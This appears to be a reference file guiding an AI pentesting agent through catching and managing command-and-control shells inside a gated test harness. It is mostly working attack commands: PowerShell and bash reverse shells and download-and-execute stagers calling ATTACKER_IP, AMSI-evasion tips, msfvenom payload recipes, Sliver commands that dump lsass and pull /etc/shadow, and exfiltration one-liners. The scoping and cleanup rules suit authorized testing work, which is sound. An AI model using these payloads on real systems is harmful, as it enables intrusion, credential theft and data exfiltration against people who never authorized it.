
# C2 Shells — Catch, Stabilize, Manage

Raw shells are caught natively: your booked port, a listener in a **session**
(`session_open`/`session_send`/`session_read`), the payload triggered over
`exec`. Metasploit and Sliver are **operator-provided** — the operator runs the
teamserver/MSF and hands you running sessions; drive the consoles in a session,
never start the servers or generate implants on your own.
Pivoting → `references/pivot-ligolo-chisel.md`.

## 1. Catching a shell

The callback port is allocated to you (`listener.alloc` in the ledger; core.md
§4): `<LISTENER_PORT>` below is your assignment's port, or one more booked with
`listener_request(purpose)` (`shell` / `http` / `c2`) when you need a second
listener — never a tool default, never one you picked. The listener must
outlive a single call — run it in a session, not over `exec`:

```bash
session_open("catch")              # then session_send:
nc -lvnp <LISTENER_PORT>           # confirmed in the image
# ncat -lvnp <LISTENER_PORT> and socat TCP-LISTEN:<LISTENER_PORT> also present (command -v to confirm)
# rlwrap nc -lvnp <LISTENER_PORT>  # line editing on the catch side (rlwrap installed)
# penelope -p <LISTENER_PORT>      # in the image; upgrades the shell itself. pwncat-vl too
```

2. Trigger the payload on the target through `exec` (the RCE context's own
   language — snippets below).
3. `session_read` the pane for the banner; `session_send` commands from here on.
   Everything you type is transcripted (`/workspace/transcripts/`), so keep
   bulk output in target-side files and pull slices, not dumps.

**Shell never arrives:** `session_read` — is the listener up? Then check egress
from the target (the callback may be filtered; try a stager below), and confirm
the payload fired at all (the RCE response, target-side logs). Don't spray
other ports — a blocked callback is an egress finding;
report it in your hand-back.

## 2. Stabilizing in a real TTY

The session is a real tmux pty, so full PTY upgrades work. On the target:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'   # primary
script -qc /bin/bash /dev/null                   # fallback (script installed)
export TERM=xterm; stty rows 40 cols 120         # size after the upgrade
```

Caveats through `session_send`: sizing is set on the target side (`stty`) —
there is no `stty raw -echo; fg` dance; if output stops mid-command, read the pane
again before assuming the shell died. `socat` full-TTY endpoints
(`socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:...`) work as a
catch-side alternative to `nc` when you control both ends.

**Restricted shell escapes:**

```bash
vi -c ':!/bin/bash'
awk 'BEGIN {system("/bin/bash")}'
find / -exec /bin/bash \; -quit
python3 -c 'import os; os.system("/bin/bash")'
ssh -t user@localhost /bin/bash
export SHELL=/bin/bash; exec /bin/bash
```

## 3. Windows shells

PowerShell/cmd reverse one-liners (same booked port):

```powershell
$c=New-Object Net.Sockets.TCPClient("ATTACKER_IP",<LISTENER_PORT>);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIENCoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$s.Write(([Text.Encoding]::ASCII.GetBytes($r)),0,$r.Length)};$c.Close()
```
```cmd
powershell -nop -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('http://ATTACKER_IP:<LISTENER_PORT>/s.ps1')"
```

**AV-aware variant** — the one-liner above matches Defender's AMSI signatures
(`iex`, `New-Object Net.Sockets.TCPClient`, the read-loop). The evasive form:
`IEX` built via array reversal (`"XEI"[-1..-3]`) stored in an environment
variable, executor resolved at runtime via `GetEnvironmentVariable`,
`[TcpClient]::new()` instead of `New-Object`, telemetry-style variable names —
techniques and detail in `skill_ref('windows-host-methodology', 'windows-evasion-loaders')` → AMSI.

**Full Windows console:** no ConPTY wrapper is confirmed in the image — drive
PowerShell over the plain reverse shell; for a real interactive desktop use the
GUI tools against an RDP/VNC surface instead.

**Process lifecycle in scheduled tasks / import hooks:**

- `threading.Thread(daemon=True)` — shell dies when parent exits.
- `threading.Thread(daemon=False)` — parent hangs; task stacks.
- **Windows:** `subprocess.Popen` with `CREATE_NEW_PROCESS_GROUP | DETACHED_PROCESS`.
- **Linux:** `subprocess.Popen` with `start_new_session=True` (or `setsid`/`nohup`).

## 4. Payload generation (msfvenom)

`msfvenom` ships with Metasploit under `/opt/tools/metasploit-framework` — the short
name is a zsh alias, not an exec/job executable (see `references/exec-safe-tools.md`
for the wrapper invocation). Match the
handler exactly — staged vs stageless must agree:

```bash
msfvenom -p windows/x64/meterpreter_reverse_https LHOST=<IP> LPORT=<LISTENER_PORT> -f exe -o s.exe    # stageless
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=<IP> LPORT=<LISTENER_PORT> -f exe -o s.exe    # staged
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=<IP> LPORT=<LISTENER_PORT> -f elf -o s.elf
msfvenom -p java/jsp_shell_reverse_tcp LHOST=<IP> LPORT=<LISTENER_PORT> -f raw -o shell.jsp
```

Raw formats (`-f c`, `-f ps1`, `-f python`, `-f dll`) for in-memory delivery →
`skill_ref('windows-host-methodology', 'windows-evasion')`. Uploading a payload to the
target is `state-change` — gate first (core.md §2).

**Stager fallback** (length cap, character filter, WAF):

```bash
curl -s http://ATTACKER_IP:<LISTENER_PORT>/s | bash
```

## 5. Metasploit (operator-provided)

Drive `msfconsole` inside a session. Handler up (operator) or confirm it via `sessions -l`:

```bash
session_open("msf")
# session_send:
msfconsole -q
msf6 > sessions -l
msf6 > sessions -i 1
meterpreter > sysinfo ; getuid ; getprivs
meterpreter > run post/multi/recon/local_exploit_suggester
meterpreter > run autoroute -s 10.10.20.0/24
msf6 > sessions            # Ctrl-Z / background from the console works; the pane keeps state
```

Long post modules: `run -j` and poll `session_read`; a shell caught in a
session upgrades with `sessions -u <session_id>` (operator handler). Meterpreter
session left on the target at hand-back = `record_cleanup` (`c2-session`).

## 6. Sliver (operator-provided)

`sliver-client` (in `/opt/tools/bin`, on PATH) in a session:

```bash
session_open("sliver")
# session_send:
sliver-client
sliver > beacons                     # or: sessions
sliver > use <id>
sliver > execute -o whoami
sliver > getprivs
sliver > procdump -n lsass.exe -s /workspace/lsass.dmp
sliver > download /etc/shadow /workspace/
sliver > socks5 start                # pivoting: also `pivots tcp`, `portfwd add`
```

**Beacons vs sessions:** beacons poll — task→result turnaround is one beacon
interval (sleep between `session_send` and `session_read`); sessions execute
synchronously. The interactive console's `use <id>` + command is the reliable
path in 1.7.3 (the one-shot `implant -s <id> <cmd>` CLI selector is broken
there — "no selection").

**Operator notes (teamserver is operator-only):** lab/internal beacon cadence —
minimum interval (Sliver enforces a 5s floor; 1s rejected), jitter 0; real
stealth-sensitive engagements — longer interval + jitter (a detection choice).
Implants generate as **shellcode by default** (Windows) — execution vehicle per
`skill_ref('windows-host-methodology', 'windows-evasion-loaders')` (donut does not apply — Sliver
shellcode is already position-independent); `--format exe` only when a file
must land on disk. Linux implants: exe or sharedlib (LD_PRELOAD). Teamserver
start always needs `GOMAXPROCS=3` — `generate` runs a Go cross-compile that
otherwise grabs every container core.

## 7. Bookkeeping

- Record the foothold: `record_map` (the host) and `record_attempt` with `outcome: achieved` and how
  access was gained as its `note`; a recovered credential goes to `evidence/` (`record_cred`) and is
  `cred-use` gated before reuse (core.md §2).
- Anything left running on the target — a meterpreter session, a beacon, an implant's process — is
  `record_cleanup` with `cleanup_kind="c2-session"`.
- The callback ports you booked stay yours until your target closes, when the
  harness releases them (core.md §4; the ledger owns the booking).
- Payload upload/implant drop on the target is `state-change` — gate first — and what you put there (the
  implant file, an account you add) is a fixture: `record_fixture` before it exists (core.md §2).

## 8. Pivoting

`references/pivot-ligolo-chisel.md` — Ligolo-ng (daemon
mode, TUN), chisel + proxychains for HTTP-only egress, SOCKS from meterpreter
(`socks5`/`autoroute`) or sliver (`socks5 start`, `pivots tcp`, `portfwd add`).

## File Transfer

### Linux

```bash
wget http://ATTACKER_IP:<LISTENER_PORT>/tool -O /tmp/tool
curl http://ATTACKER_IP:<LISTENER_PORT>/tool -o /tmp/tool
cat < /dev/tcp/ATTACKER_IP/<LISTENER_PORT> > /tmp/tool
python3 -c "import urllib.request; urllib.request.urlretrieve('http://ATTACKER_IP:<LISTENER_PORT>/tool', '/tmp/tool')"
nc -lvnp <LISTENER_PORT> > /tmp/tool
scp attacker@ATTACKER_IP:/path/to/tool /tmp/
```

### Windows

```powershell
Invoke-WebRequest http://ATTACKER_IP:<LISTENER_PORT>/tool.exe -OutFile C:\Windows\Temp\tool.exe
(New-Object Net.WebClient).DownloadFile('http://ATTACKER_IP:<LISTENER_PORT>/tool.exe','C:\Windows\Temp\tool.exe')
certutil.exe -urlcache -f http://ATTACKER_IP:<LISTENER_PORT>/tool.exe C:\Windows\Temp\tool.exe
Start-BitsTransfer -Source http://ATTACKER_IP:<LISTENER_PORT>/tool.exe -Destination C:\Windows\Temp\tool.exe
copy \\ATTACKER_IP\share\tool.exe C:\Windows\Temp\tool.exe
```

### Upload (target → attacker)

The download receiver (`python3 -m http.server`) answers GET only — a PUT fails with
501 (CPython's `http.server` implements `do_GET`/`do_HEAD` only). Use a PUT-capable
receiver on its own booked port, or a raw receiver with a matching sender:

```bash
python3 /opt/resources/linux/http-put-server.py --bind 0.0.0.0 <LISTENER_PORT>   # PUT receiver (book its port)
curl -T /path/to/loot http://ATTACKER_IP:<LISTENER_PORT>/                          # curl PUT into it
```

```bash
# raw receive/send pair — the receiver books the port, the sender dials it
nc -lvnp <LISTENER_PORT> > /tmp/loot            # receiver (catch side)
nc ATTACKER_IP <LISTENER_PORT> < /path/to/loot  # sender on the target
```

Exfiltrate-to-evidence instead when the sizes allow it: `base64 -w0` into a command
transcript, or SMB from a Windows target (`copy C:\Windows\Temp\loot.zip \\ATTACKER_IP\share\`)
against a booked receiver (`references/pivot-capture-transfer.md`).
```

## Next steps

Privesc → `skill_ref('windows-host-methodology', 'windows-privesc')` / `skill_ref('linux-host-methodology', 'linux-privesc')`.
Pivoting → `references/pivot-ligolo-chisel.md` / `references/pivot-ssh-builtin.md`.
On Windows, AV blocks payload → `skill_ref('windows-host-methodology', 'windows-evasion')`.
